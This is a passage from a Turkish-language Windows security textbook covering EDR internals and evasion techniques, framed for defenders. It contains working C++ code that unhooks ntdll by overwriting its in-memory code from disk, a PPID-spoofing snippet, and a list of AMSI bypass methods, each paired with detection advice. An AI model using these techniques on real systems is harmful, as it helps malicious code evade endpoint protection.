    
    // ── 3. Consumer aç (real-time) ──
    EVENT_TRACE_LOGFILEW logFile = {};
    logFile.LoggerName = const_cast<LPWSTR>(sessionName);
    logFile.ProcessTraceMode = PROCESS_TRACE_MODE_REAL_TIME | 
                                PROCESS_TRACE_MODE_EVENT_RECORD;
    logFile.EventRecordCallback = EventRecordCallback;
    logFile.BufferCallback = BufferCallback;
    
    TRACEHANDLE hTrace = OpenTraceW(&logFile);
    if (hTrace == INVALID_PROCESSTRACE_HANDLE) {
        std::cerr << "  OpenTrace basarisiz" << std::endl;
        ControlTraceW(0, sessionName, props, EVENT_TRACE_CONTROL_STOP);
        return 1;
    }
    
    std::cout << "\n-- Process Event'leri Dinleniyor --" << std::endl;
    
    // ── 4. Event'leri işle (blocking) ──
    // Not: ProcessTrace bloklayıcıdır. Ctrl+C ile durur.
    status = ProcessTrace(&hTrace, 1, nullptr, nullptr);
    
    // ── 5. Temizlik ──
    CloseTrace(hTrace);
    ControlTraceW(0, sessionName, props, EVENT_TRACE_CONTROL_STOP);
    std::cout << "\n  Session durduruldu ✓" << std::endl;
    
    return 0;
}
```

> [!TIP] **ETW Neden EDR'lar İçin Kritik?**
> ETW kernel-mode'da üretilir → user-mode hook'larla bypass edilemez. Saldırgan ntdll'i tamamen bypass etse bile (direct syscall), kernel ETW provider event'i üretir. Bu yüzden modern EDR'lar ETW'ye **çok** bağımlıdır. Ancak: `EtwEventWrite` fonksiyonu kernel'de NOP'lanabilir (kernel exploit gerektirir).

---

## 24.4 — AMSI (Antimalware Scan Interface)

### 🔬 Teknik Derinlik

```
AMSI Akışı:

PowerShell/VBS/JScript/Office Macro
           │
           ▼
    AmsiScanBuffer() / AmsiScanString()
           │
           ▼
    ┌──────────────────┐
    │  AMSI Provider   │ ← Windows Defender, 3rd party AV
    │  (DLL, COM)      │
    └──────────────────┘
           │
           ▼
    AMSI_RESULT:
      AMSI_RESULT_CLEAN         = 0  → Temiz
      AMSI_RESULT_NOT_DETECTED  = 1  → Tespit edilmedi
      AMSI_RESULT_DETECTED      = 32768 → MALware tespit!

Bypass Yöntemleri (EDR perspektifinden bilinmeli):
  1. amsi.dll'deki AmsiScanBuffer'ı patch (RET 0 yaz)
  2. AmsiInitialize → COM interface'i manipüle et
  3. Reflection ile .NET'te AMSI context'i null yap
  4. Obfuscation: AMSI signature'larını atlatacak encode

Savunma:
  - ETW ile AmsiScanBuffer çağrılarını izle
  - amsi.dll integrity check (hash kontrolü)
  - Kernel callback ile amsi.dll unload tespiti
```

---

## 24.5 — Kernel Callback'ler (Bilgi Düzeyinde)

> [!NOTE] Bu bölüm kernel callback'leri user-mode perspektifinden anlatır. Kernel driver yazımı Bölüm 15'te işlenmiştir.

```
Kritik Kernel Callback'ler:

Callback                              Ne İzler            Bypass Zorluğu
─────────────────────────────────    ──────────────         ──────────────
PsSetCreateProcessNotifyRoutineEx    Yeni process           Çok Zor
PsSetCreateThreadNotifyRoutine       Yeni thread            Çok Zor
PsSetLoadImageNotifyRoutine          DLL/EXE yükleme        Çok Zor
ObRegisterCallbacks                  Handle açma/kopyalama  Çok Zor
CmRegisterCallbackEx                 Registry okuma/yazma   Zor
FltRegisterFilter (Minifilter)       Dosya IO               Orta
```

**User-mode'dan callback tespiti:**

```cpp
// Kernel callback listesi doğrudan user-mode'dan okunamaz.
// Ama dolaylı yollarla tespit edebilirsiniz:

// 1. NtQuerySystemInformation(SystemKernelDebuggerInformationEx)
//    → Kernel debugger aktif mi?

// 2. Kernel driver listesi → hangi driver'lar yüklü?
//    EnumDeviceDrivers() + GetDeviceDriverBaseNameA()

// 3. WinDbg ile (kernel debug modunda):
//    kd> !callback
//    kd> !NotifyRoutine
//    kd> dx @$cursession.Processes
```

---

## 24.6 — Tespit Katmanları Özet Tablosu

| Katman | Mekanizma | Güç | Kör Nokta |
|--------|-----------|-----|-----------|
| **IAT Hook** | Import tablosu değiştirme | Düşük | Direct syscall ile bypass |
| **Inline Hook** | Fonksiyon giriş byte'ları | Orta | ntdll disk kopyasıyla unhook |
| **ETW** | Kernel telemetri | Yüksek | Kernel exploit ile NOP'lama |
| **Kernel Callback** | PsNotify, ObCallback | Çok Yüksek | Kernel driver unload/patch |
| **AMSI** | Script/bellek tarama | Orta | amsi.dll patch, obfuscation |
| **Minifilter** | Dosya IO filtreleme | Yüksek | Doğrudan disk IO (rare) |

---

## 24.7 — 🏭 Proje: EDR Detection Analyzer

Bu araç, mevcut sistemde hangi EDR/AV mekanizmalarının aktif olduğunu tespit eder:

```cpp
// edr_analyzer.cpp → hooklar (24.2), driver listesi (24.5) ve
// ETW session listesi birleştirilir.
// Bu bölümdeki tüm mini örneklerin birleşimi olarak ödev bırakılmıştır.
```

---

## 24.8 — Bölüm Özeti

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `hook_detector.cpp` | ntdll inline hook tespiti (JMP/CALL pattern) | Savunma — hook var mı kontrol |
| `etw_process_monitor.cpp` | ETW real-time process event dinleme | Savunma — kernel-level telemetri |
| AMSI bilgisi | AmsiScanBuffer mekanizması ve bypass yöntemleri | Bilgi — saldırı+savunma |
| Kernel callback bilgisi | PsNotify, ObCallback akışları | Bilgi — mimari farkındalık |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "EDR Detection Analyzer" (Orta)
Tek bir araçta birleştir:
1. ntdll hook kontrolü (12 kritik fonksiyon)
2. Yüklü kernel driver listesi (`EnumDeviceDrivers`)
3. Bilinen EDR driver isimleriyle eşleştirme (CrowdStrike: csagent.sys, Defender: WdFilter.sys, vb.)
4. ETW session listesi
5. AMSI DLL yüklü mü kontrolü
6. Çıktıyı renkli konsol + JSON

### Ödev 2: "ETW Network Monitor" (İleri)
Microsoft-Windows-Kernel-Network provider'ı kullanarak:
- Tüm TCP bağlantılarını real-time logla
- PID → process adı eşlemesi yap
- Bilinen C2 portlarına (4444, 5555, 8080, 8443) bağlantı → alert üret
- Log dosyasını AES-GCM ile şifrele (Bölüm 22)

---

*Sonraki Bölüm: **Bölüm 25 — Evasion Teknikleri: Unhooking, Direct Syscall, Process Injection ve PPID Spoofing***


# BÖLÜM 25: Evasion Teknikleri — Unhooking, Direct Syscall, Process Injection ve PPID Spoofing

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Savunmayı atlatmak, savunmayı anlamaktan geçer. Savunmayı güçlendirmek, saldırıyı anlamaktan geçer. İkisi birlikte öğrenilmezse, ikisi de yarımdır."*

---

## 25.0 — Bu Bölümde Ne Öğreneceksin?

> **Ön Koşullar:** Bölüm 11 (IAT/EAT), 12 (Process/Thread), 13 (NTAPI/Direct Syscall), 14 (Virtual Memory), 24 (EDR Mimarisi)

- **Unhooking**: EDR hook'larını kaldırarak orijinal ntdll'i geri yükleme
- **Direct Syscall**: ntdll'i tamamen bypass ederek kernel'e doğrudan geçiş
- **Process Injection**: Başka process'e kod enjeksiyonu (6 farklı teknik)
- **PPID Spoofing**: Sahte parent process ile güvenilir görünme
- Her tekniğin **EDR tarafından nasıl tespit edildiğini** ve savunma stratejilerini

> [!NOTE] **Modern C++ Disiplini**
> Tüm handle'lar RAII wrapper ile yönetilir. Bellek tahsisleri RAII scope guard ile korunur. Exception fırlatılsa bile kaynak sızıntısı olmaz.

> [!IMPORTANT] **Etik ve Yasal Uyarı**
> Bu teknikleri sadece kendi kontrol ettiğiniz test ortamlarında, yasal izinle kullanın. Yetkisiz kullanım suçtur. Amaç: bu saldırıları tespit eden savunma araçları geliştirmek.

---

## 25.1 — Unhooking: EDR Hook'larını Kaldırma

### 🏘️ Köylü Mantığı

EDR, ntdll fonksiyonlarının başına "alarm" koymuştu (JMP hook). Unhooking = o alarmları sökmek. Nasıl? ntdll'in **orijinal temiz kopyasını** diskten okuyup, bellekteki bozulmuş kopyayı üzerine yazarak.

### 🔬 Teknik Derinlik

```
Unhooking Stratejileri:

1. Disk'ten Temiz Kopya (Full ntdll remap):
   → C:\Windows\System32\ntdll.dll'i oku
   → .text section'ını bellekteki ntdll'in .text'i üzerine yaz
   → Tüm hook'lar TEMİZLENDİ

2. Bilinen Temiz Byte'ları Geri Yaz (Targeted):
   → Sadece hooklanmış fonksiyonun ilk 5-8 byte'ını geri yaz
   → Daha az gürültülü ama bilgi gerektirir

3. Syscall Stub'ını Yeniden İnşa Et:
   → Syscall numarasını bul + yeni stub yaz
   → ntdll'e hiç dokunmadan çalışır

4. İkinci ntdll Map (ntdll from KnownDlls):
   → \KnownDlls\ntdll.dll section'ından yeni mapping yap
   → Orijinal ntdll'e dokunulmaz, ikinci temiz kopya kullanılır
```

### 📌 Mini Örnek: ntdll Unhooking (Disk Tabanlı)

```cpp
// unhooker.cpp
// Derleme: cl /EHsc /W4 /std:c++17 unhooker.cpp
// DİKKAT: Bu program ntdll'in .text section'ını değiştirir!
// Sadece test ortamında kullanın.

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <string>
#include <vector>

// RAII Wrappers
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = INVALID_HANDLE_VALUE) : h_(h) {}
    ~WinHandle() { if (h_ != INVALID_HANDLE_VALUE && h_) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ != INVALID_HANDLE_VALUE && h_ != nullptr; }
    explicit operator bool() const { return IsValid(); }
};

struct MappedView {
    void* base = nullptr;
    ~MappedView() { if (base) UnmapViewOfFile(base); }
    MappedView(const MappedView&) = delete;
    MappedView& operator=(const MappedView&) = delete;
    MappedView() = default;
};

bool UnhookNtdll() {
    std::cout << "\n-- ntdll Unhooking (Disk Tabanli) --" << std::endl;
    
    // 1. Bellekteki ntdll'in base adresini bul
    auto* memNtdll = reinterpret_cast<uint8_t*>(GetModuleHandleA("ntdll.dll"));
    if (!memNtdll) { std::cerr << "  ntdll bulunamadi!" << std::endl; return false; }
    
    std::cout << "  Bellekteki ntdll : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(memNtdll) << std::dec << std::endl;
    
    // 2. Diskteki ntdll.dll'i aç ve map et (temiz kopya)
    WinHandle hFile(CreateFileA(
        "C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ, FILE_SHARE_READ, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    if (!hFile) { std::cerr << "  ntdll.dll acilamadi!" << std::endl; return false; }
    
    WinHandle hMapping(CreateFileMappingA(
        hFile.Get(), nullptr, PAGE_READONLY, 0, 0, nullptr));
    if (!hMapping) { std::cerr << "  Mapping olusturulamadi!" << std::endl; return false; }
    
    MappedView diskView;
    diskView.base = MapViewOfFile(hMapping.Get(), FILE_MAP_READ, 0, 0, 0);
    if (!diskView.base) { std::cerr << "  Map edilemedi!" << std::endl; return false; }
    
    auto* diskNtdll = static_cast<uint8_t*>(diskView.base);
    std::cout << "  Diskteki ntdll   : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(diskNtdll) << std::dec << std::endl;
    
    // 3. Bellekteki ve diskteki PE header'ları parse et
    auto* memDos = reinterpret_cast<IMAGE_DOS_HEADER*>(memNtdll);
    auto* memNt  = reinterpret_cast<IMAGE_NT_HEADERS*>(memNtdll + memDos->e_lfanew);
    
    auto* diskDos = reinterpret_cast<IMAGE_DOS_HEADER*>(diskNtdll);
    auto* diskNt  = reinterpret_cast<IMAGE_NT_HEADERS*>(diskNtdll + diskDos->e_lfanew);
    
    // 4. .text section'ı bul
    auto* memSection = IMAGE_FIRST_SECTION(memNt);
    for (WORD i = 0; i < memNt->FileHeader.NumberOfSections; i++, memSection++) {
        if (strcmp(reinterpret_cast<char*>(memSection->Name), ".text") == 0) {
            std::cout << "  .text section bulundu:" << std::endl;
            std::cout << "    RVA          : 0x" << std::hex 
                      << memSection->VirtualAddress << std::endl;
            std::cout << "    Virtual Size : 0x" << memSection->Misc.VirtualSize << std::endl;
            std::cout << "    Raw Offset   : 0x" << memSection->PointerToRawData 
                      << std::dec << std::endl;
            
            // 5. Bellekteki .text'i yazılabilir yap
            void* textAddr = memNtdll + memSection->VirtualAddress;
            SIZE_T textSize = memSection->Misc.VirtualSize;
            DWORD oldProtect;
            
            if (!VirtualProtect(textAddr, textSize, PAGE_EXECUTE_READWRITE, &oldProtect)) {
                std::cerr << "  VirtualProtect basarisiz!" << std::endl;
                return false;
            }
            
            // 6. Diskteki temiz .text'i bellektekinin üzerine yaz
            memcpy(textAddr, 
                   diskNtdll + memSection->PointerToRawData, 
                   textSize);
            
            // 7. İzni geri al
            VirtualProtect(textAddr, textSize, oldProtect, &oldProtect);
            
            std::cout << "  [+] " << textSize << " byte uzerine yazildi" << std::endl;
            std::cout << "  [+] ntdll UNHOOK edildi ✓" << std::endl;
            return true;
        }
    }
    
    std::cerr << "  .text section bulunamadi!" << std::endl;
    return false;
}

// Hook durumunu kontrol et (Bölüm 24'teki detector)
void CheckHookStatus(const char* funcName) {
    auto* func = reinterpret_cast<uint8_t*>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), funcName));
    if (!func) return;
    
    bool hooked = !(func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1);
    
    std::cout << "  " << std::left << std::setw(28) << funcName << " → ";
    if (hooked) std::cout << "[HOOKED]";
    else        std::cout << "[CLEAN ]";
    
    std::cout << " Bytes: ";
    for (int i = 0; i < 6; i++)
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << (int)func[i] << " ";
    std::cout << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== ntdll Unhooker ===" << std::endl;
    
    // Önce mevcut durumu kontrol et
    std::cout << "\n-- Unhook ONCESI --" << std::endl;
    CheckHookStatus("NtCreateFile");
    CheckHookStatus("NtOpenProcess");
    CheckHookStatus("NtAllocateVirtualMemory");
    CheckHookStatus("NtWriteVirtualMemory");
    
    // Unhook
    bool success = UnhookNtdll();
    
    if (success) {
        // Sonrası kontrol
        std::cout << "\n-- Unhook SONRASI --" << std::endl;
        CheckHookStatus("NtCreateFile");
        CheckHookStatus("NtOpenProcess");
        CheckHookStatus("NtAllocateVirtualMemory");
        CheckHookStatus("NtWriteVirtualMemory");
    }
    
    // Savunma perspektifi
    std::cout << "\n-- EDR Bu Unhooking'i Nasil Tespit Eder --" << std::endl;
    std::cout << "  1. ETW: NtProtectVirtualMemory(ntdll .text, RWX) cagrisini izle" << std::endl;
    std::cout << "  2. Integrity check: ntdll .text hash'ini periyodik kontrol et" << std::endl;
    std::cout << "  3. Kernel callback: hook'un geri yazildigini kernel'den tespit" << std::endl;
    std::cout << "  4. CFG: hook'suz fonksiyonlarin beklenmedik call-site'lardan" << std::endl;
    std::cout << "     cagirilmasi → Control Flow Guard ihlali" << std::endl;
    
    return 0;
}
```

> [!CAUTION] **UB Tehlikesi: ntdll .text Section Yazımı**
> `memcpy` ile çalışan kodun üzerine yazmak derleyici perspektifinden UB'dir — ancak bu, OS internals ve güvenlik araştırmasında standart bir tekniktir. `VirtualProtect` ile RWX izin verilmeli ve yazım sonrası `FlushInstructionCache` çağrılmalıdır (x86'da gerekli olmasa da ARM'da zorunludur).

---

## 25.2 — Direct Syscall

### 🔬 Teknik Derinlik

Direct syscall, ntdll'i tamamen atlayarak **doğrudan** kernel'e geçiş yapar. EDR'ın ntdll hook'ları çalışmaz çünkü ntdll fonksiyonları hiç çağrılmaz.

```
Normal Çağrı Zinciri:
  CreateFile() → kernel32!CreateFileW → ntdll!NtCreateFile [HOOKED] → syscall → kernel

Direct Syscall:
  Kendi kodum → mov r10, rcx; mov eax, SYSCALL_NUM; syscall → kernel
                ↑ ntdll tamamen bypass edildi, hook çalışmadı
```

```cpp
// direct_syscall.cpp
// Derleme: cl /EHsc /W4 /std:c++17 direct_syscall.cpp
// Bu örnek syscall numarasını runtime'da ntdll'den çıkarır

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <vector>
#include <string>

// Syscall numarasını ntdll'deki stub'dan çıkar
// Beklenen pattern: 4C 8B D1  B8 [XX XX 00 00]  0F 05  C3
//                   mov r10,rcx  mov eax, NUM    syscall ret
int32_t ExtractSyscallNumber(const char* funcName) {
    auto* func = reinterpret_cast<uint8_t*>(
        GetProcAddress(GetModuleHandleA("ntdll.dll"), funcName));
    
    if (!func) return -1;
    
    // Hook kontrolü: ilk byte JMP ise hooklanmış
    if (func[0] == 0xE9 || (func[0] == 0xFF && func[1] == 0x25)) {
        std::cout << "    [!] " << funcName << " HOOKLANMIS — syscall no guvenilmez" << std::endl;
        // Hook olsa bile offset 4'teki sayıyı okumayı dene
        // (bazı hook'lar orijinal byte'ları korur)
    }
    
    // Normal stub: 4C 8B D1 B8 [4 byte syscall number]
    if (func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1 && func[3] == 0xB8) {
        return *reinterpret_cast<int32_t*>(func + 4);
    }
    
    // Hooklanmışsa alternatif: neighbour sorting
    // (komşu fonksiyonların syscall numaralarından çıkarım)
    return -1;
}

int main() {
    std::cout << "=== Direct Syscall — Numara Cikarici ===" << std::endl;
    
    std::vector<const char*> funcs = {
        "NtCreateFile",         "NtOpenProcess",
        "NtAllocateVirtualMemory", "NtWriteVirtualMemory",
        "NtProtectVirtualMemory",  "NtCreateThreadEx",
        "NtOpenThread",           "NtClose",
        "NtQuerySystemInformation","NtReadVirtualMemory",
        "NtMapViewOfSection",     "NtCreateSection",
        "NtQueueApcThread",       "NtSetContextThread"
    };
    
    std::cout << "\n  " << std::left << std::setw(32) << "Fonksiyon" 
              << "Syscall #" << std::endl;
    std::cout << "  " << std::string(45, '-') << std::endl;
    
    for (auto* name : funcs) {
        int32_t num = ExtractSyscallNumber(name);
        std::cout << "  " << std::left << std::setw(32) << name;
        if (num >= 0) {
            std::cout << "0x" << std::hex << std::setfill('0') 
                      << std::setw(4) << num << std::dec << std::setfill(' ');
        } else {
            std::cout << "(bulunamadi)";
        }
        std::cout << std::endl;
    }
    
    // Syscall stub şablonu (bilgilendirme)
    std::cout << "\n-- Direct Syscall Stub (x64 Assembly) --" << std::endl;
    std::cout << R"(
  ; Ornek: NtAllocateVirtualMemory direct syscall
  mov r10, rcx              ; 1. parametre (HANDLE)
  mov eax, <SYSCALL_NUM>    ; Syscall numarasi (runtime'da cikartilir)
  syscall                   ; Ring 0 gecisi
  ret                       ; Donus
  
  ; Bu stub bellekte VirtualAlloc(RWX) ile olusturulur
  ; veya .asm dosyasinda MASM ile yazilir.
)" << std::endl;
    
    // EDR tespiti
    std::cout << "-- EDR Direct Syscall'i Nasil Tespit Eder --" << std::endl;
    std::cout << "  1. ETW: Kernel event'leri HALA uretilir (syscall kernel'de)" << std::endl;
    std::cout << "  2. Call stack analizi: syscall ntdll'den degil," << std::endl;
    std::cout << "     baska bir modülden (veya unbacked memory'den) geliyorsa → ALERT" << std::endl;
    std::cout << "  3. Thread-Intelligence ETW: Microsoft-Windows-Threat-Intelligence" << std::endl;
    std::cout << "     provider'i bellek tahsis/protect olaylarini izler" << std::endl;
    std::cout << "  4. Kernel callback: NtAllocateVirtualMemory → kernel'de callback atesler" << std::endl;
    
    return 0;
}
```

---

## 25.3 — Process Injection Teknikleri

### 🔬 6 Farklı Injection Yöntemi

```
Teknik                      API Zinciri                           Tespit Zorluğu
───────────────────────    ─────────────────────────────────     ──────────────
1. Classic DLL Injection   OpenProcess → VirtualAllocEx →          Kolay
                           WriteProcessMemory → CreateRemoteThread
                           + LoadLibrary

2. Shellcode Injection     OpenProcess → VirtualAllocEx(RWX) →    Orta
                           WriteProcessMemory → CreateRemoteThread

3. APC Injection          OpenProcess → VirtualAllocEx →           Orta-Zor
                           WriteProcessMemory → QueueUserAPC
                           (alertable thread gerektirir)

4. Thread Hijacking       OpenThread → SuspendThread →             Zor
                           GetThreadContext → SetThreadContext →
                           ResumeThread
                           (CreateRemoteThread YOK!)

5. Process Hollowing      CreateProcess(SUSPENDED) →              Zor
                           NtUnmapViewOfSection →
                           VirtualAllocEx → WriteProcessMemory →
                           SetThreadContext(RIP) → ResumeThread

6. Early Bird Injection   CreateProcess(SUSPENDED) →              Çok Zor
                           QueueUserAPC(main thread) →
                           ResumeThread
                           (DLL yüklenmeden ÖNCE çalışır!)
```

### 📌 Mini Örnek: APC Injection (Savunma Projesi)

```cpp
// apc_injection_detector.cpp
// Derleme: cl /EHsc /W4 /std:c++17 apc_injection_detector.cpp
// Bu kod kendi process'inde APC injection mekanizmasını GÖSTERIR,
// ardından tespit stratejilerini açıklar.

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <atomic>

// RAII wrapper
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = nullptr) : h_(h) {}
    ~WinHandle() { if (h_ && h_ != INVALID_HANDLE_VALUE) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    WinHandle(WinHandle&& o) noexcept : h_(o.h_) { o.h_ = nullptr; }
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ && h_ != INVALID_HANDLE_VALUE; }
};

static std::atomic<int> g_apcCount{0};

// APC callback — normalde bu shellcode olurdu
void CALLBACK ApcCallback(ULONG_PTR param) {
    g_apcCount++;
    std::cout << "  [APC] Callback calisti! Parametre: " << param 
              << " (thread: " << GetCurrentThreadId() << ")" << std::endl;
}

// Alertable wait yapan thread (APC'nin çalışması için gerekli)
DWORD WINAPI AlertableThread(LPVOID param) {
    std::cout << "  [Thread " << GetCurrentThreadId() << "] Alertable beklemeye girdi" << std::endl;
    
    // SleepEx(INFINITE, TRUE) → alertable wait
    // APC kuyruğuna eklenen fonksiyonlar BURADA çalışır
    SleepEx(2000, TRUE);
    
    std::cout << "  [Thread " << GetCurrentThreadId() << "] Bekleme bitti, "
              << g_apcCount << " APC islendi" << std::endl;
    return 0;
}

int main() {
    std::cout << "=== APC Injection Mekanizmasi ===" << std::endl;
    
    // 1. Alertable thread oluştur
    WinHandle hThread(CreateThread(nullptr, 0, AlertableThread, nullptr, 0, nullptr));
    if (!hThread.IsValid()) {
        std::cerr << "  Thread olusturulamadi!" << std::endl;
        return 1;
    }
    
    Sleep(100); // Thread'in beklemeye girmesini bekle
    
    // 2. APC kuyruğuna fonksiyon ekle
    // Gerçek saldırıda: QueueUserAPC(shellcodeAddr, hRemoteThread, 0)
    // Biz kendi thread'imize yapıyoruz (güvenli demo)
    
    std::cout << "\n  APC kuyruguna 3 callback ekleniyor..." << std::endl;
    QueueUserAPC(ApcCallback, hThread.Get(), 100);
    QueueUserAPC(ApcCallback, hThread.Get(), 200);
    QueueUserAPC(ApcCallback, hThread.Get(), 300);
    
    // 3. Thread'in işlemesini bekle
    WaitForSingleObject(hThread.Get(), 5000);
    
    // Injection mekanizması açıklaması
    std::cout << "\n-- APC Injection Saldiri Akisi --" << std::endl;
    std::cout << R"(
  Saldirgannin yaptigi:
  1. OpenProcess(hedef_pid)     → hedef process'e eris
  2. VirtualAllocEx(RWX)         → hedef bellekte alan ayir
  3. WriteProcessMemory(shellcode) → shellcode yaz
  4. Hedefin threadlerini bul (CreateToolhelp32Snapshot)
  5. QueueUserAPC(shellcodeAddr, hThread, 0)
     → Thread alertable wait'e girdiginde shellcode calisir
  
  Avantaj: CreateRemoteThread KULLANILMIYOR → daha az süpheli
  Dezavantaj: Thread alertable state'e girmeli (Sleep, WaitFor*Ex)
)" << std::endl;
    
    // Tespit stratejileri
    std::cout << "-- EDR Tespit Stratejileri --" << std::endl;
    std::cout << "  1. ETW: NtQueueApcThread cagrisini izle" << std::endl;
    std::cout << "     (cross-process APC = yuksek alarm)" << std::endl;
    std::cout << "  2. Call stack: QueueUserAPC neredem cagriliyor?" << std::endl;
    std::cout << "     (unbacked memory → ALERT)" << std::endl;
    std::cout << "  3. Bellek tarama: hedef process'te yeni RWX bolge" << std::endl;
    std::cout << "  4. PsSetCreateThreadNotifyRoutine:" << std::endl;
    std::cout << "     yeni thread yoksa ama kod calismaya basladiysa → APC!" << std::endl;
    
    return 0;
}
```

---

## 25.4 — PPID Spoofing

### 🔬 Teknik Derinlik

PPID (Parent Process ID) spoofing, bir process'i farklı bir parent'tan başlatılmış gibi gösterir. EDR'lar "cmd.exe'yi kim başlattı?" diye bakar — eğer parent explorer.exe ise normal, ama powershell.exe ise şüpheli. PPID spoofing bu zinciri kırar.

```cpp
// ppid_spoof_demo.cpp
// Derleme: cl /EHsc /W4 /std:c++17 ppid_spoof_demo.cpp
// Bu kod BİLGİLENDİRME amaçlıdır — mekanizmayı gösterir.

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <TlHelp32.h>

// RAII
class WinHandle {
    HANDLE h_;
public:
    explicit WinHandle(HANDLE h = nullptr) : h_(h) {}
    ~WinHandle() { if (h_ && h_ != INVALID_HANDLE_VALUE) CloseHandle(h_); }
    WinHandle(const WinHandle&) = delete;
    WinHandle& operator=(const WinHandle&) = delete;
    HANDLE Get() const { return h_; }
    bool IsValid() const { return h_ && h_ != INVALID_HANDLE_VALUE; }
};

// PID'den process adı bul
std::string GetProcessName(DWORD pid) {
    WinHandle hSnap(CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0));
    if (!hSnap.IsValid()) return "(bilinmiyor)";
    
    PROCESSENTRY32 pe = {};
    pe.dwSize = sizeof(pe);
    if (Process32First(hSnap.Get(), &pe)) {
        do {
            if (pe.th32ProcessID == pid) return pe.szExeFile;
        } while (Process32Next(hSnap.Get(), &pe));
    }
    return "(bilinmiyor)";
}

int main() {
    std::cout << "=== PPID Spoofing Mekanizmasi ===" << std::endl;
    
    // Mevcut process bilgisi
    DWORD myPid = GetCurrentProcessId();
    std::cout << "  Mevcut PID : " << myPid << std::endl;
    std::cout << "  Mevcut PPID: (Process Explorer ile bakılabilir)" << std::endl;
    
    // PPID Spoofing mekanizması açıklaması
    std::cout << "\n-- PPID Spoofing Nasil Calisir --" << std::endl;
    std::cout << R"(
  PROC_THREAD_ATTRIBUTE_PARENT_PROCESS ozelligini kullanarak
  CreateProcess cagirisinda sahte parent belirleyebilirsin:

  Kod:
    STARTUPINFOEXW siEx = {};
    siEx.StartupInfo.cb = sizeof(siEx);

    SIZE_T attrSize;
    InitializeProcThreadAttributeList(nullptr, 1, 0, &attrSize);
    siEx.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(..., attrSize);
    InitializeProcThreadAttributeList(siEx.lpAttributeList, 1, 0, &attrSize);

    // Sahte parent: explorer.exe'nin handle'i
    HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, explorerPid);

    UpdateProcThreadAttribute(siEx.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
        &hParent, sizeof(HANDLE), nullptr, nullptr);

    CreateProcessW(L"cmd.exe", ...,
        EXTENDED_STARTUPINFO_PRESENT, ..., &siEx.StartupInfo, &pi);

    // Sonuc: cmd.exe'nin PPID'si = explorer.exe
    // Task Manager ve Process Explorer bunu gosterir

  Sonuc:
    EDR "cmd.exe'yi explorer.exe baslatti" sanir → normal gibi gorunur
    Gercekte → kendi malware process'imiz baslatti
)" << std::endl;
    
    // Tespit
    std::cout << "-- EDR PPID Spoofing'i Nasil Tespit Eder --" << std::endl;
    std::cout << "  1. Kernel callback: PsSetCreateProcessNotifyRoutineEx" << std::endl;
    std::cout << "     → PS_CREATE_NOTIFY_INFO.CreatingThreadId GERCEK parent'i icerir" << std::endl;
    std::cout << "     → EPROCESS.RealParentProcessId ≠ EPROCESS.InheritedFromUniqueProcessId" << std::endl;
    std::cout << "       ise PPID spoof tespit!" << std::endl;
    std::cout << "  2. ETW: Process creation event'inde ParentProcessId" << std::endl;
    std::cout << "     vs CreatingProcessId farki kontrol edilir" << std::endl;
    std::cout << "  3. Handle analizi: parent process'in handle'inda" << std::endl;
    std::cout << "     PROCESS_CREATE_PROCESS yetkisi yoksa → spoof" << std::endl;
    
    return 0;
}
```

---

## 25.5 — Teknik Karşılaştırma Tablosu

| Teknik | API Kullanımı | Gürültü | Tespit Zorluğu | Savunma |
|--------|---------------|---------|----------------|---------|
| **Unhooking** | VirtualProtect + memcpy | Düşük | Orta | ntdll integrity check |
| **Direct Syscall** | Hiç (inline asm) | Çok Düşük | Orta | Call stack analizi |
| **DLL Injection** | CreateRemoteThread | Yüksek | Kolay | Kernel callback |
| **APC Injection** | QueueUserAPC | Orta | Orta | ETW + thread monitor |
| **Thread Hijacking** | Set/GetThreadContext | Düşük | Zor | CONTEXT değişim izleme |
| **Process Hollowing** | NtUnmapViewOfSection | Orta | Zor | Bellek-disk PE karşılaştırma |
| **PPID Spoofing** | UpdateProcThreadAttribute | Çok Düşük | Orta | Kernel CreatingThreadId |

---

## 25.6 — Bölüm Özeti

| Proje | Teknik | Perspektif |
|-------|--------|-----------|
| `unhooker.cpp` | ntdll .text section disk tabanlı temizleme | Atlatma + Savunma farkındalığı |
| `direct_syscall.cpp` | Syscall numara çıkarıcı | Analiz — runtime SSN extraction |
| `apc_injection_detector.cpp` | APC mekanizması demo + tespit stratejileri | Savunma — injection tespiti |
| `ppid_spoof_demo.cpp` | PPID spoofing mekanizması açıklaması | Bilgi — tespit stratejileri |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Injection Detector" (Orta)
Çalışan tüm process'leri tarayarak injection belirtisi arayan araç:
- RWX bellek bölgeleri (unbacked executable)
- ntdll hook kontrolü (her process için)
- Yeni oluşturulmuş thread'lerin başlangıç adresi module dışında mı?
- Sonuçları JSON formatında raporla

### Ödev 2: "Syscall Stub Generator" (İleri)
Runtime'da herhangi bir Nt* fonksiyonu için direct syscall stub üreten araç:
